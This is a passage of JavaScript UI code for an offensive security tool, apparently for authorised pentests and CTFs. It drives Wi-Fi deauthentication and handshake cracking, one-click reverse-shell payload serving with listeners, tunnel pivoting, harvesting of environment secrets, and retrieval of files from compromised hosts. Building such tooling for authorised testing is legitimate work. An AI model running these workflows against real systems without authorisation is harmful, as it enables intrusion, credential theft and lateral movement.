      isTgt && n.in_scope ? h("button", { class: "ghost small", title: "Déconnecter cet appareil pour capturer son handshake",
        onclick: () => wifiRun("wifi-deauth", { client: c.mac }) }, "Désauthentifier") : null));
    return h("tr", { class: isTgt ? "wifi-target" : "" },
      h("td", {}, n.essid || h("span", { class: "muted" }, "(caché)")), h("td", {}, h("code", {}, n.bssid)),
      h("td", {}, n.channel), h("td", {}, [n.privacy, n.auth].filter(Boolean).join(" ")), h("td", {}, `${n.power} dBm`),
      h("td", {}, clients.length ? clients : h("span", { class: "muted small" }, "aucun")),
      h("td", {}, n.in_scope
        ? (isTgt ? h("span", { class: "badge ok" }, "visé") : h("button", { class: "small", onclick: () => aim(n) }, "Viser"))
        : h("span", { class: "muted small", title: "Ajoute son BSSID ou son ESSID au scope Wi-Fi pour pouvoir le viser" }, "hors scope")));
  });
  return h("div", { class: "panel" }, h("h3", {}, `Réseaux (${w.networks.length})`),
    h("table", {}, h("thead", {}, h("tr", {}, ...["ESSID", "BSSID", "Canal", "Sécurité", "Signal", "Clients", ""].map((x) => h("th", {}, x)))),
      h("tbody", {}, rows)));
}

function wifiCapturesPanel(w) {
  const caps = (w.captures || []).filter((c) => c.exists).reverse();
  return h("div", { class: "panel" }, h("h3", {}, "Captures"),
    caps.length
      ? caps.map((c) => h("div", { class: "row" }, h("code", { class: "grow" }, c.name),
          h("button", { class: "small", onclick: () => wifiRun("hcxpcapngtool", { capture: c.path }) }, "Convertir pour hashcat"),
          h("button", { class: "ghost small", onclick: () => wifiRun("aircrack", { capture: c.path }) }, "aircrack-ng")))
      : h("p", { class: "muted small" }, "Pas encore de capture. Les hashes WPA convertis arrivent dans Identifiants : bouton « Casser » (hashcat -m 22000)."));
}

function wifiNextPanel() {
  const iface = h("input", { value: S.reg.defaults.wifi_iface || "wlan0", size: 8 });
  const key = S.state.creds.find((c) => c.service === "wifi" && c.kind === "mot de passe");
  const tgt = S.state.wifi_target || {};
  const go = async () => {
    try {
      const r = await api(`/api/wifi/subnet?iface=${encodeURIComponent(iface.value)}`);
      newWorkspaceDialog({ name: `wifi-${(tgt.essid || "reseau").replace(/[^A-Za-z0-9_.-]/g, "-").slice(0, 30)}`,
        target: r.subnet, mode: S.state.mode === "ctf" ? "ctf" : "reel" });
    } catch (e) { toast(e.message, true); }
  };
  return h("div", { class: "panel" }, h("h3", {}, "Après la clé : le réseau devient une cible"),
    key ? h("p", {}, "Clé trouvée pour ", h("strong", {}, key.user), " : ",
      h("button", { class: "small", onclick: () => wifiRun("wifi-connect", { essid: key.user, password: key.secret }) }, "Se connecter")) : null,
    h("div", { class: "row" }, h("span", {}, "Carte connectée :"), iface,
      h("button", { class: "small", onclick: go }, "Nouvelle cible pour ce réseau")),
    h("p", { class: "muted small" }, "ChocoScan lit l'adresse de la carte (ex : 192.168.1.0/24) et ouvre « Nouvelle cible » : recon, énumération et AD habituels sur le réseau interne."));
}

function wifiHardwarePanel() {
  return h("details", { class: "panel" }, h("summary", {}, h("strong", {}, "Matériel conseillé")),
    h("ul", {},
      h("li", {}, h("strong", {}, "Une clé USB Wi-Fi compatible mode moniteur et injection. "),
        "Chipsets reconnus par Kali sans pilote à compiler : Atheros AR9271 (2,4 GHz, très fiable), MediaTek MT7612U (2,4 et 5 GHz), Realtek RTL8812AU (pilote parfois à installer). Exemples : Alfa AWUS036NHA, Alfa AWUS036ACH."),
      h("li", {}, h("strong", {}, "Un PC portable. "), "Il faut être à portée du réseau, souvent dans les locaux du client, sur batterie."),
      h("li", {}, h("strong", {}, "Une VM ? "), "Possible, à condition de passer la clé USB à la VM : la carte interne n'est jamais vue comme une carte Wi-Fi."),
      h("li", {}, h("strong", {}, "Un GPU pour casser. "), "hashcat -m 22000 va des dizaines de fois plus vite sur une carte graphique. Sans GPU, aircrack-ng ou une petite wordlist.")),
    h("p", { class: "muted small" }, "Badges sur les outils : 📡 carte Wi-Fi, 💻 PC portable, 🎮 GPU, ✅ sans matériel. Survole-les pour le détail."));
}

function revshellChain(r) {
  const step = (ok, text) => h("li", {}, ok ? "✅ " : "❌ ", text);
  const again = (what) => ((r.reused || []).includes(what) ? " (déjà lancé, réutilisé)" : "");
  return [
    h("ul", { class: "small" },
      step(r.serve_job, `Payload servi : ${r.url}${again("serveur")}`),
      step(r.listener_job, `Listener sur le port ${r.lport}${again("listener")}`)),
    h("p", { class: "small" }, h("strong", {}, "À exécuter sur la cible, une seule au choix :")),
    ...r.trigger.map((t) => h("div", { class: "shell" },
      h("div", { class: "card-head" }, h("strong", {}, t.name), h("span", { class: "badge" }, r.os),
        h("button", { class: "small", onclick: () => copy(t.cmd) }, "Copier")),
      h("pre", { class: "preview" }, t.cmd))),
  ];
}

// L'onglet est redessiné dès qu'un job se termine : la saisie et la commande affichée restent
const RV = { ws: "", lhost: null, lport: null, os: "linux", chain: null };

function revshellBlock() {
  if (RV.ws !== S.ws) Object.assign(RV, { ws: S.ws, lhost: null, lport: null, os: "linux", chain: null });
  const lhost = h("input", { value: RV.lhost ?? (S.state.lhost || S.lhost), placeholder: "IP tun0" });
  const lport = h("input", { value: RV.lport ?? (S.reg.defaults.lport || "4444"), size: 6 });
  const list = h("div");
  const ws = S.ws;
  const gen = async (save = false) => {
    const val = lhost.value.trim();
    if (!val) { list.replaceChildren(h("p", { class: "muted" }, "Indique ton IP (tun0 sur HTB) pour générer les shells.")); return; }
    try {
      const shells = await api(`/api/revshells?lhost=${encodeURIComponent(val)}&lport=${encodeURIComponent(lport.value)}`);
      list.replaceChildren(...shells.map((s) => h("div", { class: "shell" },
        h("div", { class: "card-head" }, h("strong", {}, s.name), h("span", { class: "badge" }, s.os),
          h("button", { class: "small ghost", onclick: () => copy(s.cmd) }, "Copier")),
        h("pre", { class: "preview" }, s.cmd))));
      if (save && ws && val !== (S.state?.lhost || "")) {
        api(`/api/workspaces/${ws}`, { method: "PATCH", body: { lhost: val } })
          .then(() => { if (S.ws === ws && S.state) S.state.lhost = val; })
          .catch(() => {});
      }
    } catch (e) { list.replaceChildren(h("p", { class: "error" }, e.message)); }
  };
  lhost.oninput = () => { RV.lhost = lhost.value; clearTimeout(gen._t); gen._t = setTimeout(() => gen(true), 300); };
  lport.oninput = () => { RV.lport = lport.value; clearTimeout(gen._t); gen._t = setTimeout(() => gen(false), 300); };
  gen(false);
  // Tout en un clic : payload servi, listener lancé, commande à coller sur la cible
  const osSel = h("select", { onchange: () => { RV.os = osSel.value; } },
    [["linux", "Linux"], ["windows", "Windows"]].map(([v, l]) => h("option", { value: v, selected: v === RV.os }, l)));
  const chain = h("div", {}, RV.chain ? revshellChain(RV.chain) : null);
  const go = h("button", { onclick: async () => {
    const val = lhost.value.trim();
    const port = Number(lport.value);
    if (!val) return toast("Indique ton IP (LHOST) : tun0 sur HTB", true);
    if (!Number.isInteger(port) || port < 1 || port > 65535) return toast("LPORT invalide (1 à 65535)", true);
    go.disabled = true;
    try {
      const r = await api(`/api/workspaces/${ws}/revshell`, { method: "POST",
        body: { lhost: val, lport: port, os: osSel.value } });
      if (S.ws !== ws) return;
      RV.chain = r;
      chain.replaceChildren(...revshellChain(r));
      await refreshJobs();
      if (r.listener_job && S.ws === ws) await selectShell(r.listener_job);
      if (r.notes.length) toast(r.notes.join(" · "), true);
      else toast("Listener prêt : lance la commande sur la cible");
    } catch (e) { RV.chain = null; chain.replaceChildren(h("p", { class: "error" }, e.message)); }
    finally { go.disabled = false; }
  } }, "⚡ Tout préparer");
  // Ports des listeners qui attendent déjà : pratique quand plusieurs shells tournent
  const live = SH.list.filter((x) => x.alive && x.port);
  return h("div", { class: "panel" }, h("h3", {}, "Reverse shells"),
    h("div", { class: "row left" }, h("label", {}, "LHOST", lhost), h("label", {}, "LPORT", lport),
      h("label", {}, "Cible", osSel), go),
    h("p", { class: "muted small" }, "« Tout préparer » sert le payload, lance le listener et te donne la commande à exécuter sur la cible."),
    chain,
    live.length ? h("p", { class: "hint small" },
      `Listeners en écoute : ${live.map((x) => `${x.name} (port ${x.port})`).join(", ")}. `
      + "Chaque shell reçu devient une session à part dans la console.") : null,
    fold("payloads", "Ou un payload à copier, sans serveur ni listener lancés", () => list));
}

// ── Mission : coffre d'identifiants commun et chemin d'attaque ────────────────
// Une mission relie plusieurs cibles. Le serveur calcule tout (mission.py) ; ici on
// dessine la carte et on copie les identifiants du coffre dans la cible ouverte.
function svgEl(tag, attrs = {}, ...children) {
  const el = document.createElementNS("http://www.w3.org/2000/svg", tag);
  for (const [k, v] of Object.entries(attrs)) {
    if (k.startsWith("on")) el.addEventListener(k.slice(2), v); else el.setAttribute(k, v);
  }
  el.append(...children.filter((c) => c != null));
  return el;
}

function chainMap(m) {
  const W = 160, H = 48, COL = 290, ROW = 74, PAD = 14;
  const cut = (s, n) => (s.length > n ? s.slice(0, n - 1) + "…" : s);
  const kids = {};
  m.nodes.forEach((n) => (kids[n.parent] = kids[n.parent] || []).push(n));
  const pos = {};
  let row = 0;
  // En profondeur d'abord : chaque machine à droite de celle qui y mène
  const place = (n) => {
    const first = row;
    (kids[n.name] || []).forEach(place);
    if (row === first) row += 1;
    pos[n.name] = { x: PAD + (n.depth + 1) * COL, y: PAD + ((first + row - 1) / 2) * ROW };
  };
  (kids[""] || []).forEach(place);
  const me = { x: PAD, y: PAD + ((row - 1) / 2) * ROW };
  const depthOf = Object.fromEntries(m.nodes.map((n) => [n.name, n.depth]));
  const sideways = m.edges.some((e) => depthOf[e.from] === depthOf[e.to]);
  const deepest = Math.max(...m.nodes.map((n) => n.depth));
  const width = 2 * PAD + (deepest + 1) * COL + W + (sideways ? 170 : 0), height = 2 * PAD + (row - 1) * ROW + H + 26;

  // Un seul trait par couple de machines, avec tous ses motifs
  const pairs = {};
  for (const e of m.edges) {
    const p = pairs[`${e.from}>${e.to}`] = pairs[`${e.from}>${e.to}`] || { from: e.from, to: e.to, pivot: false, creds: [] };
    if (e.kind === "pivot") p.pivot = true; else p.creds.push(e.label);
  }
  const line = (a, b, cls, label) => {
    const x1 = a.x + W, y1 = a.y + H / 2, x2 = b.x, y2 = b.y + H / 2;
    const ahead = x2 > x1, side = a.x === b.x;            // même colonne : on contourne par la droite
    const low = Math.max(a.y, b.y) + H + 20;
    const d = side ? `M${x1},${y1} C${x1 + 60},${y1} ${x1 + 60},${y2} ${x1 + 6},${y2}` : ahead ? `M${x1},${y1} C${x1 + 50},${y1} ${x2 - 50},${y2} ${x2 - 6},${y2}`
      : `M${a.x + W / 2},${a.y + H} C${a.x + W / 2},${low} ${b.x + W / 2},${low} ${b.x + W / 2},${b.y + H + 6}`;
    const at = side ? [x1 + 50, (y1 + y2) / 2 + 4] : ahead ? [(x1 + x2) / 2, (y1 + y2) / 2 - 6] : [(a.x + b.x + W) / 2, low - 2];
    return svgEl("g", { class: `chain-edge ${cls}` }, svgEl("path", { d, "marker-end": "url(#chain-arrow)" }),
      label ? svgEl("text", { x: at[0], y: at[1], "text-anchor": side ? "start" : "middle" }, svgEl("title", {}, label), cut(label, 19)) : null);
  };
  const box = (p, cls, title, sub, open) => svgEl("g", { class: `chain-node ${cls}`, transform: `translate(${p.x},${p.y})`,
    ...(open ? { role: "button", tabindex: 0, onclick: open, onkeydown: (e) => { if (e.key === "Enter") open(); } } : {}) },
    svgEl("title", {}, `${title}\n${sub}`), svgEl("rect", { width: W, height: H, rx: 8 }),
    svgEl("text", { x: 12, y: 20, class: "name" }, cut(title, 18)), svgEl("text", { x: 12, y: 37, class: "sub" }, cut(sub, 24)));

  return h("div", { class: "chain" },
    svgEl("svg", { width, height, viewBox: `0 0 ${width} ${height}`, role: "img", "aria-label": `Chemin d'attaque de ${m.nodes.length} cibles` },
      svgEl("defs", {}, svgEl("marker", { id: "chain-arrow", viewBox: "0 0 8 8", refX: 6, refY: 4, markerWidth: 7, markerHeight: 7, orient: "auto" },
        svgEl("path", { d: "M0,0 L8,4 L0,8 z" }))),
      ...m.nodes.filter((n) => !n.parent).map((n) => line(me, pos[n.name], "direct", "")),
      ...Object.values(pairs).map((p) => line(pos[p.from], pos[p.to], p.pivot ? "pivot" : "cred",
        [p.pivot ? "pivot" : null, p.creds.length ? `🔑 ${p.creds.join(", ")}` : null].filter(Boolean).join(" · "))),
      box(me, "me", "Toi", "ta machine"),
      ...m.nodes.map((n) => box(pos[n.name], `${(STAGE[n.stage] || ["", "st-new"])[1]}${n.name === S.ws ? " current" : ""}`,
        n.name, `${n.target} · ${(STAGE[n.stage] || [n.stage])[0]}`,
        async () => { $("#dlg-overview").close(); S.phase = "dashboard"; await loadWorkspaces(n.name); }))));
}

function missionPanel() {
  const ws = S.ws;
  const box = h("div", {}, h("p", { class: "muted" }, "Chargement…"));
  const draw = async () => {
    let m;
    try { m = await api(`/api/workspaces/${ws}/mission`); }
    catch (e) { box.replaceChildren(h("p", { class: "error" }, e.message)); return; }
    const name = h("input", { value: m.mission, placeholder: "Choco Corp", list: "missions", maxlength: 60 });
    const via = h("select", {}, h("option", { value: "" }, "directement"),
      m.targets.map((t) => h("option", { value: t, selected: t === m.via }, t)));
    const save = async () => {
      // N'envoyer que ce qui a changé : passer par une cible fait entrer dans SA mission
      const body = {};
      if (name.value.trim() !== m.mission) body.mission = name.value.trim();
      if (via.value !== m.via) body.via = via.value;
      try {
        await api(`/api/workspaces/${ws}/mission`, { method: "PUT", body });
        toast("Mission enregistrée");
        if (S.ws === ws) await refreshState();
      } catch (e) { toast(e.message, true); }
    };
    box.replaceChildren(...[
      h("div", { class: "row left" }, h("label", { class: "grow" }, "Nom", name,
        h("datalist", { id: "missions" }, m.missions.map((x) => h("option", { value: x })))),
        h("label", {}, "Atteinte en passant par", via), h("button", { onclick: save }, "Enregistrer")),
      h("p", { class: "muted small" }, "Les cibles d'une même mission partagent un coffre d'identifiants (onglet Identifiants) "
        + "et une carte du chemin d'attaque. « + Cible » dans l'onglet Pivot remplit tout seul la machine de passage."),
      m.nodes.length > 1 ? chainMap(m) : null].filter(Boolean));
  };
  draw();
  return h("div", { class: "panel" }, h("h3", {}, "🔗 Mission"), box);
}

function vaultPanel() {
  const ws = S.ws;
  const box = h("div", {}, h("p", { class: "muted" }, "Chargement…"));
  const show = new Set();
  const take = async (items) => {
    try {
      const r = await api(`/api/workspaces/${ws}/mission/creds`, { method: "POST",
        body: { refs: items.map((i) => [i.where[0].ws, i.where[0].id]) } });
      toast(`${r.added} identifiant(s) copié(s), à tester sur cette cible`);
      if (S.ws === ws) await refreshState();
    } catch (e) { toast(e.message, true); }
  };
  api(`/api/workspaces/${ws}/mission`).then((m) => {
    const missing = m.vault.filter((i) => !i.here);
    const draw = () => box.replaceChildren(...[
      m.vault.length ? h("div", { class: "res-wrap" }, h("table", { class: "creds" },
        h("tr", {}, ["Utilisateur", "Secret", "Type", "Trouvé sur", "Valide sur", ""].map((x) => h("th", {}, x))),
        m.vault.map((i, n) => h("tr", {},
          h("td", {}, h("code", {}, i.user || "—")),
          h("td", { class: "secret" }, h("code", { title: "Afficher / masquer",
            onclick: () => { show.has(n) ? show.delete(n) : show.add(n); draw(); } }, !i.secret ? "—" : show.has(n) ? i.secret : "•".repeat(8))),
          h("td", {}, h("span", { class: "badge" }, i.kind)),
          h("td", { class: "small", title: i.where[0].source }, i.where[0].ws),
          h("td", {}, i.valid_on.length ? i.valid_on.flatMap((x) => [h("span", { class: "badge ok" }, x), " "]) : h("span", { class: "muted small" }, "pas encore testé")),
          h("td", {}, i.here ? h("span", { class: "muted small" }, "déjà ici")
            : h("button", { class: "small", onclick: () => take([i]) }, "Utiliser ici"))))))
        : h("p", { class: "muted" }, "Aucun identifiant dans la mission pour l'instant."),
      missing.length > 1 ? h("div", { class: "row left" }, h("button", { class: "ghost small", onclick: () => take(missing) }, `Tout copier ici (${missing.length})`)) : null,
      h("p", { class: "muted small" }, "Une copie arrive « pas testé ». Marque-la « valide » quand elle marche : le lien apparaît sur la carte de la mission."),
    ].filter(Boolean));
    draw();
  }).catch((e) => box.replaceChildren(h("p", { class: "error" }, e.message)));
  return h("div", { class: "panel" }, h("h3", {}, `🔗 Coffre de la mission « ${S.state.mission} »`), box);
}

// ── Pivot réseau : tunnel, routage des outils, carte de l'interne ─────────────
// Le cas qui a motivé ce bloc : un shell dans un conteneur Docker, la vraie cible
// sur l'hôte en 172.17.0.1, injoignable depuis le VPN. Ici on choisit le tunnel,
// on fait sortir les autres outils par lui, et on cartographie ce que voit la
// machine compromise.
const PV = { map: null, os: "linux" };

function pivotBlock() {
  const box = h("div");
  const render = async () => {
    let v;
    try { v = await api(`/api/workspaces/${S.ws}/pivot`); }
    catch (e) { box.replaceChildren(h("p", { class: "error" }, e.message)); return; }
    if (!box.isConnected) return;                // onglet ou cible changés entre-temps
    PV.map = v.map && Object.keys(v.map).length ? v.map : null;
    box.replaceChildren(tunnelsPanel(v, render), mapPanel(v, render));
  };
  render();
  return box;
}

function tunnelsPanel(v, reload) {
  const rows = v.tunnels.map((t) => {
    const port = h("input", { value: t.socks_port || "", size: 6, placeholder: "1080" });
    return h("tr", { class: t.active ? "active-row" : "" },
      h("td", {}, h("span", { class: `dot ${t.up ? "up" : "down"}` }), " ", t.label,
        t.active ? h("span", { class: "badge ok" }, "utilisé") : null),
      h("td", { class: "muted small" }, t.kind === "tun" ? "interface (routes)" : "proxy SOCKS"),
      h("td", {}, t.kind === "tun" ? h("span", { class: "muted small" }, "—")
        : h("span", { class: "row left" }, port,
            h("button", { class: "ghost small", title: "Enregistrer le port SOCKS de ce tunnel",
              onclick: async () => {
                try { await api(`/api/workspaces/${S.ws}/pivot/port`, { method: "POST", body: { job: t.id, port: Number(port.value) } }); reload(); }
                catch (e) { toast(e.message, true); } } }, "OK"))),
      h("td", { class: "muted small", title: t.command },
        t.up ? (t.probed ? "debout (SOCKS testé)" : "job en cours") : (t.running ? "job en cours, SOCKS muet" : t.status)),
      h("td", {}, t.up && !t.active
        ? h("button", { class: "small", onclick: async () => {
            try { await api(`/api/workspaces/${S.ws}/pivot/active`, { method: "POST", body: { job: t.id } }); reload(); }
            catch (e) { toast(e.message, true); } } }, "Utiliser")
        : h("button", { class: "ghost small", onclick: () => selectJob(t.id) }, "Console")));
  });

  const route = h("input", { type: "checkbox", checked: v.route_requested });
  route.onchange = async () => {
    try { await api(`/api/workspaces/${S.ws}/pivot/route`, { method: "POST", body: { on: route.checked } }); reload(); }
    catch (e) { toast(e.message, true); route.checked = !route.checked; }
  };
  const subnets = h("input", { value: (v.subnets || []).join(", "), class: "grow", placeholder: "172.17.0.0/16, 10.10.0.0/24" });

  return h("div", { class: "panel" }, h("h3", {}, "Tunnel"),
    h("p", { class: "hint small" },
      "Monte un tunnel avec un outil ci-dessus (chisel, ligolo-ng, sshuttle, SSH -D) depuis un shell obtenu, "
      + "puis choisis-le ici. L'état n'est pas deviné : ChocoScan teste la poignée de main SOCKS sur le port local."),
    v.tunnels.length
      ? h("table", { class: "creds" }, h("thead", {}, h("tr", {}, ...["Tunnel", "Type", "Port SOCKS", "État", ""].map((x) => h("th", {}, x)))),
          h("tbody", {}, ...rows))
      : h("p", { class: "muted" }, "Aucun tunnel lancé pour l'instant."),
    h("label", { class: "chk" }, route,
      h("span", {}, "Router scan, Repeater et vérification des CVE à travers le tunnel")),
    h("p", { class: "muted small" },
      v.route_tools
        ? (v.kind === "tun"
          ? "Actif : tunnel par interface (ligolo / sshuttle), les outils sortent par les routes, sans proxychains."
          : `Actif : les outils sont préfixés par proxychains sur 127.0.0.1:${(v.socks || {}).port}. `
            + "Les scans en paquets bruts (-sS, -sU) ne passent pas par un SOCKS : ils sont ramenés à -sT -Pn.")
        : v.route_requested ? "Demandé, mais aucun tunnel n'est debout : les outils partent en direct."
        : "Coupé : les outils partent en direct depuis ta machine."),
    v.route_requested && v.kind !== "tun" && !v.proxychains
      ? h("p", { class: "error" }, "proxychains n'est pas installé (apt install proxychains4) : impossible de router les outils.")
      : null,
    h("div", { class: "row left" }, h("label", { class: "grow" }, "Sous-réseaux internes routés", subnets),
      h("button", { class: "ghost small", onclick: async () => {
        try { await api(`/api/workspaces/${S.ws}/pivot/subnets`, { method: "POST", body: { subnets: subnets.value.split(",").map((x) => x.trim()).filter(Boolean) } }); toast("Sous-réseaux enregistrés"); reload(); }
        catch (e) { toast(e.message, true); } } }, "Enregistrer")));
}

function mapPanel(v, reload) {
  const cmds = h("div");
  const loadCmds = async () => {
    try {
      const { commands } = await api(`/api/pivot/commands?os=${encodeURIComponent(PV.os)}`);
      cmds.replaceChildren(...commands.map((c) => h("div", { class: "shell" },
        h("div", { class: "card-head" }, h("strong", {}, c.label),
          activeShell() ? h("button", { class: "small", title: `Envoyer dans le shell actif (${activeShell().name})`,
            onclick: () => { const t = sendToShell(c.cmd + "\n"); if (t) toast(`Envoyé dans « ${t.name} » — copie la sortie ici`); } }, "Lancer") : null,
          h("button", { class: "small ghost", onclick: () => copy(c.cmd) }, "Copier")),
        h("p", { class: "muted small" }, c.why),
        h("pre", { class: "preview" }, c.cmd))));
    } catch (e) { cmds.replaceChildren(h("p", { class: "error" }, e.message)); }
  };
  loadCmds();
  onShells(cmds, loadCmds);
  const osSeg = h("div", { class: "seg" });
  const drawOs = () => osSeg.replaceChildren(
    ...[["linux", "Linux"], ["windows", "Windows"]].map(([os, label]) =>
      h("button", { type: "button", class: `seg-btn${PV.os === os ? " active ctf" : ""}`,
        onclick: () => { PV.os = os; drawOs(); loadCmds(); } }, label)));
  drawOs();

  const input = h("textarea", { rows: 6, placeholder: "Colle ici la sortie des commandes ci-dessus (ip a, ip route, arp…) ou tout le log du shell." });
  const out = h("div");
  const drawMap = (m) => out.replaceChildren(...(m ? mapView(m) : [h("p", { class: "muted" }, "Rien à afficher.")]));
  const analyse = async (text) => {
    if (!text.trim()) { toast("Colle d'abord une sortie réseau", true); return; }
    try {
      PV.map = await api(`/api/workspaces/${S.ws}/pivot/map`, { method: "POST", body: { text } });
      drawMap(PV.map);
    } catch (e) { out.replaceChildren(h("p", { class: "error" }, e.message)); }
  };
  drawMap(PV.map);

  return h("div", { class: "panel" }, h("h3", {}, "Réseau interne vu depuis la cible"),
    h("p", { class: "hint small" },
      "Les commandes ne font que lire. « Lancer » les envoie dans le shell actif, puis « Analyser la console » relit "
      + "ce qui est affiché : ChocoScan en tire les sous-réseaux, les voisins ARP, les ports en écoute et les cibles à viser par le tunnel."),
    osSeg,
    cmds,
    h("h4", {}, "Analyser"),
    input,
    h("div", { class: "row left" },
      h("button", { onclick: () => analyse(input.value) }, "Analyser le texte collé"),
      h("button", { class: "ghost", title: "Analyse directement ce qui est affiché dans la console",
        onclick: () => analyse(consoleText()) }, "Analyser la console")),
    out);
}

function mapView(m) {
  const target = (t) => h("tr", {},
    h("td", {}, h("code", {}, t.ip)),
    h("td", { class: "muted small" }, t.why),
    h("td", {}, h("button", { class: "ghost small", title: "Créer une cible ChocoScan pour cet hôte interne",
      onclick: () => newWorkspaceDialog({ name: `interne-${t.ip.replace(/\./g, "-")}`, target: t.ip, scope: t.ip,
        mission: S.state.mission || "", via: S.ws }) }, "+ Cible")));
  const subnet = (s) => h("tr", { class: s.pivot ? "c-verify" : "" },
    h("td", {}, h("code", {}, s.subnet)),
    h("td", {}, h("span", { class: `badge${s.kind === "conteneur" ? " warn" : ""}` }, s.kind)),
    h("td", { class: "muted small" }, (s.reachable ? "Déjà joignable depuis ta machine. " : "À atteindre par le tunnel. ") + (s.note || "")));
  return [
    h("p", { class: "hint small" }, m.summary || ""),
    m.container ? h("p", { class: "hint warn-text" },
      "Shell dans un conteneur : la passerelle par défaut est l'hôte (souvent 172.17.0.1). "
      + "C'est presque toujours la vraie cible, et elle n'est joignable que par ce shell.") : null,
    m.targets && m.targets.length ? h("div", {}, h("h4", {}, "Cibles repérées"),
      h("table", { class: "creds" }, h("tbody", {}, ...m.targets.slice(0, 60).map(target)))) : null,
    m.subnets && m.subnets.length ? h("div", {}, h("h4", {}, "Sous-réseaux"),
      h("table", { class: "creds" }, h("tbody", {}, ...m.subnets.map(subnet)))) : null,
    m.listening && m.listening.length ? h("div", {}, h("h4", {}, "Ports en écoute sur la cible"),
      h("p", { class: "muted small" }, "Un service en écoute sur 127.0.0.1 n'est atteignable que par le tunnel."),
      h("div", { class: "chips" }, ...m.listening.slice(0, 60).map((l) => h("span", { class: `chip${l.local_only ? " sus" : ""}` },
        `${l.address}:${l.port}/${l.proto}`)))) : null,
    m.dns && m.dns.length ? h("p", { class: "muted small" }, `DNS interne : ${m.dns.join(", ")}`) : null,
    m.hosts && m.hosts.length ? h("p", { class: "muted small" },
      `Noms codés en dur : ${m.hosts.slice(0, 10).map((x) => `${x.ip} ${x.names.join(" ")}`).join(" · ")}`) : null,
  ].filter(Boolean);
}

// ── Post-exploit : secrets de l'environnement du process compromis ────────────
const PE = { os: localStorage.getItem("chocopeos") || "linux" };

function secretsBlock() {
  const cmds = h("div");
  const shellLive = () => !!activeShell();      // session active (pas forcément celle affichée)
  const loadCmds = async () => {
    try {
      const { commands } = await api(`/api/postexploit/commands?os=${encodeURIComponent(PE.os)}`);
      cmds.replaceChildren(...commands.map((c) => h("div", { class: "shell" },
        h("div", { class: "card-head" }, h("strong", {}, c.label),
          shellLive() ? h("button", { class: "small", title: `Envoyer dans le shell actif (${activeShell().name})`,
            onclick: () => { const t = sendToShell(c.cmd + "\n"); if (t) toast(`Envoyé dans « ${t.name} »`); } }, "Lancer") : null,
          h("button", { class: "small ghost", onclick: () => copy(c.cmd) }, "Copier")),
        h("p", { class: "muted small" }, c.why),
        h("pre", { class: "preview" }, c.cmd))));
    } catch (e) { cmds.replaceChildren(h("p", { class: "error" }, e.message)); }
  };
  const osSeg = h("div", { class: "seg" });
  const drawOs = () => osSeg.replaceChildren(
    ...[["linux", "Linux"], ["windows", "Windows"]].map(([os, label]) =>
      h("button", { type: "button", class: `seg-btn${PE.os === os ? " active ctf" : ""}`,
        onclick: () => { PE.os = os; localStorage.setItem("chocopeos", os); drawOs(); loadCmds(); } }, label)));
  drawOs();
  loadCmds();
  onShells(cmds, loadCmds);

  // Analyse d'une sortie collée : extrait les secrets probables, masqués, enregistrables
  const input = h("textarea", { rows: 6, placeholder: "Colle ici la sortie de « env », un .env, un dump SQLite… ChocoScan en extrait les secrets." });
  const out = h("div");
  const scan = async () => {
    if (!input.value.trim()) { out.replaceChildren(h("p", { class: "muted" }, "Rien à analyser.")); return; }
    try {
      const { findings, creds } = await api("/api/postexploit/scan", { method: "POST", body: { text: input.value } });
      if (!findings.length) { out.replaceChildren(h("p", { class: "muted" }, "Aucun secret repéré dans ce texte.")); return; }
      out.replaceChildren(
        h("p", { class: "hint small" }, `${findings.length} secret(s) probable(s). Masqués ici ; vérifie avant d'enregistrer.`),
        h("table", { class: "creds" }, h("tbody", {}, ...findings.map((f, i) => h("tr", {},
          h("td", {}, h("span", { class: "badge" }, f.kind)),
          h("td", {}, f.name ? h("code", {}, f.name) : h("span", { class: "muted" }, "—")),
          h("td", { class: "secret" }, h("code", { title: "Copier le secret en clair", onclick: () => copy(f.value) }, f.masked)),
          h("td", {}, h("button", { class: "ghost small", title: "Enregistrer dans les identifiants", onclick: () => saveCred(creds[i]).then(() => toast("Identifiant enregistré")) }, "Enregistrer")))))));
    } catch (e) { out.replaceChildren(h("p", { class: "error" }, e.message)); }
  };

  return h("div", { class: "panel" }, h("h3", {}, "Secrets de l'environnement"),
    h("p", { class: "hint small" }, "Après un shell : lis l'environnement du process, les fichiers de config (.env, config.php…) et les bases SQLite (type langflow.db). Les commandes ne font que lire. « Lancer » les envoie dans le shell actif (barre « Shells » de la console, un clic pour changer de session)."),
    osSeg,
    cmds,
    h("h4", {}, "Analyser une sortie"),
    input,
    h("div", { class: "row left" }, h("button", { onclick: scan }, "Chercher les secrets")),
    out);
}

// ── Post-exploit : rapatrier un fichier de la cible par la console ────────────
function consoleText() { return allLines().map((l) => l.plain).join("\n"); }

function lootBlock() {
  const shellLive = () => !!activeShell();      // session active (pas forcément celle affichée)
  const path = h("input", { placeholder: "/var/www/app/langflow.db", class: "grow" });
  const cmdBox = h("div");
  const gen = async () => {
    if (!path.value.trim()) { cmdBox.replaceChildren(); return; }
    try {
      const g = await api(`/api/postexploit/grab-command?path=${encodeURIComponent(path.value)}&os=${encodeURIComponent(PE.os)}`);
      cmdBox.replaceChildren(h("div", { class: "shell" },
        h("div", { class: "card-head" }, h("strong", {}, g.name),
          shellLive() ? h("button", { class: "small", title: `Envoyer dans le shell actif (${activeShell().name})`,
            onclick: () => { const t = sendToShell(g.cmd + "\n"); if (t) { selectShell(t.id); toast(`Envoyé dans « ${t.name} » — attends le bloc puis « Récupérer »`); } } }, "Lancer") : null,
          h("button", { class: "small ghost", onclick: () => copy(g.cmd) }, "Copier")),
        h("pre", { class: "preview" }, g.cmd)));
    } catch (e) { cmdBox.replaceChildren(h("p", { class: "error" }, e.message)); }
  };
  path.oninput = () => { clearTimeout(path._t); path._t = setTimeout(gen, 300); };
  onShells(cmdBox, () => { if (path.value.trim()) gen(); });

  const result = h("div");
  const list = h("div");
  const refresh = async () => {
    try {
      const { files } = await api(`/api/workspaces/${S.ws}/loot`);
      list.replaceChildren(files.length
        ? h("table", { class: "creds" }, h("tbody", {}, ...files.map((f) => h("tr", {},
            h("td", {}, h("code", {}, f.name)),
            h("td", { class: "muted small" }, `${(f.size / 1024).toFixed(1)} Ko`),
            h("td", {}, h("button", { class: "ghost small", title: "Clé SSH, .zip ou base KeePass : ssh2john/zip2john/keepass2john + john", onclick: () => crackLoot(f) }, "Casser"),
              h("button", { class: "ghost small", onclick: () => dlLoot(f.name) }, "Télécharger"),
